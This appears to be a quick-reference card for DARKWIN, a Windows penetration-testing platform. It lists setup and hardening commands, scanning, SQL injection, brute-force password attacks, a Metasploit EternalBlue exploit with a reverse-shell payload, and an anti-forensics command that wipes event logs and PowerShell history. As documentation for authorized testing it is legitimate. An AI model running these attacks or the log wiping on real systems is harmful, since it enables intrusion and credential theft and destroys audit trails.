# DARKWIN Platform - Quick Reference Card

## 🚀 Essential Commands

### Setup & Initialization
```powershell
# Interactive setup wizard
.\DARKWIN_FirstRun.ps1

# Load helper functions
Import-Module .\scripts\DarkwinHelpers.psm1

# Validate installation
.\scripts\installation\system_validator.ps1 -ValidationLevel Comprehensive -GenerateReport
```

### Tool Management
```powershell
# Install tools
.\scripts\installation\tool_orchestrator.ps1 -ToolSet Essential
.\scripts\installation\tool_orchestrator.ps1 -ToolSet Full

# Check for updates
.\scripts\maintenance\update_manager_advanced.ps1 -Mode Check

# Update all tools
.\scripts\maintenance\update_manager_advanced.ps1 -Mode Update -AutoApprove

# Rollback a tool
.\scripts\maintenance\update_manager_advanced.ps1 -Mode Rollback -ToolName "nmap"
```

### Security Operations
```powershell
# Apply hardening
.\scripts\security\hardening_engine.ps1 -Profile Balanced -ComplianceFramework CIS

# Store credential
.\scripts\security\credential_vault.ps1 -Action Store -Category SSH -Name "server1" -Username "admin"

# Retrieve credential
.\scripts\security\credential_vault.ps1 -Action Retrieve -Category SSH -Name "server1"

# Clean evidence
.\scripts\security\anti_forensics\anti_forensics_toolkit.ps1 -Mode CleanupAll -SecureErase
```

### Network Configuration
```powershell
# Setup VPN
.\scripts\networking\network_orchestrator.ps1 -Action SetupVPN -VPNConfig "config.ovpn"

# Enable TOR
.\scripts\networking\network_orchestrator.ps1 -Action EnableTOR

# Test connectivity
.\scripts\networking\network_orchestrator.ps1 -Action TestConnectivity
```

### Using Helper Functions
```powershell
# After loading module: Import-Module .\scripts\DarkwinHelpers.psm1

Install-DarkwinTools -ToolSet Essential
Enable-DarkwinSecurity -Profile Balanced
Test-DarkwinInstallation -Level Standard
Update-DarkwinTools
Add-DarkwinCredential -Name "server1" -Category SSH -Username "admin" -Password (Read-Host -AsSecureString)
Get-DarkwinCredential -Name "server1" -Category SSH
Connect-DarkwinVPN -ConfigFile "config.ovpn"
Enable-DarkwinTOR
Clear-DarkwinEvidence -Mode Selective -Targets @("EventLogs","PowerShellHistory")
Invoke-QuickScan -Target "192.168.1.100" -ScanType Full
Get-DarkwinStatus
```

## 🛠️ Common Tool Commands

### Reconnaissance
```powershell
# Nmap scans
nmap -sV 192.168.1.100                    # Version detection
nmap -sS -sV -O -p- 192.168.1.100        # Full scan
nmap -sn 192.168.1.0/24                  # Network discovery

# DNS enumeration
dnsenum target.com
amass enum -d target.com

# OSINT
theHarvester -d target.com -b all
```

### Web Application Testing
```powershell
# Directory fuzzing
ffuf -u https://target.com/FUZZ -w wordlist.txt
gobuster dir -u https://target.com -w wordlist.txt

# SQL injection
sqlmap -u "https://target.com/page?id=1" --batch --dbs

# Web proxy
burpsuite
zap.bat
```

### Password Attacks
```powershell
# Hash cracking
hashcat -m 1000 -a 0 hashes.txt rockyou.txt

# Network authentication
hydra -L users.txt -P passwords.txt 192.168.1.100 ssh
crackmapexec smb 192.168.1.0/24 -u admin -p passwords.txt
```

### Exploitation
```powershell
# Metasploit
msfconsole
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.1.100
set PAYLOAD windows/x64/meterpreter/reverse_tcp
exploit
```

## 📁 Important Directories

```
C:\DARKWIN\
├── Scripts\          # All PowerShell scripts
├── Tools\            # Installed security tools
├── Config\           # Configuration files
├── Logs\             # System and tool logs
├── Reports\          # Generated reports
├── Secure\           # Credential vault
├── Backups\          # Tool backups
└── Temp\             # Temporary files
```

## 📊 Validation & Reports

```powershell
# System validation
.\scripts\installation\system_validator.ps1 -ValidationLevel Quick
.\scripts\installation\system_validator.ps1 -ValidationLevel Standard
.\scripts\installation\system_validator.ps1 -ValidationLevel Comprehensive -GenerateReport

# License compliance
.\scripts\maintenance\license_manager.ps1 -Action Scan
.\scripts\maintenance\license_manager.ps1 -Action Report

# Update report
.\scripts\maintenance\update_manager_advanced.ps1 -Mode Report

# Hardening audit
.\scripts\security\hardening_engine.ps1 -AuditOnly -GenerateReport
```

## 🔒 Security Profiles

### Hardening Profiles
- **Paranoid**: Maximum security, may break compatibility
- **Balanced**: Recommended for most users
- **Minimal**: Basic security, maximum compatibility

### Tool Sets
- **Essential**: ~50 core tools (30 min install)
- **Full**: 800+ tools (2-4 hours install)
- **Web**: Web application testing tools
- **Network**: Network security tools
- **Password**: Password attack tools
- **Custom**: User-defined selection

## 🆘 Troubleshooting

```powershell
# Check logs
Get-Content "C:\DARKWIN\Logs\Installation\*.log" -Tail 50
Get-Content "C:\DARKWIN\Logs\Updates\*.log" -Tail 50

# Reset network
netsh winsock reset
netsh int ip reset
ipconfig /flushdns

# Disable proxy
Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Internet Settings" -Name ProxyEnable -Value 0

# Check firewall
Get-NetFirewallProfile
Get-NetFirewallRule | Where-Object {$_.Enabled -eq $true}
```

## 📚 Documentation Locations

- **README.md** - Platform overview
- **SETUP.md** - Installation guide
- **SUMMARY.md** - Complete project summary
- **ARCHITECTURE.md** - Visual diagrams
- **quick_start_guide.md** - Essential workflows
- **troubleshooting.md** - Common issues
- **ethical_guidelines.md** - Usage ethics
- **nist_mapping.md** - Compliance framework

## 🔗 Support Resources

- **Documentation**: `C:\DARKWIN\documentation\`
- **Website**: https://darkwin.free.nf
- **Online Docs**: https://darkwin-os.vercel.app
- **GitHub**: https://github.com/darkwin/darkwin-os
- **Email**: viphacker.100.org@gmail.com

## ⚠️ Legal Reminders

✅ **Always obtain written authorization**  
✅ **Follow ethical guidelines**  
✅ **Comply with all laws**  
✅ **Document everything**  
✅ **Responsible disclosure**

---

**DARKWIN v3.0** - Professional Penetration Testing Platform  
*Empowering Security Professionals Worldwide* 🛡️
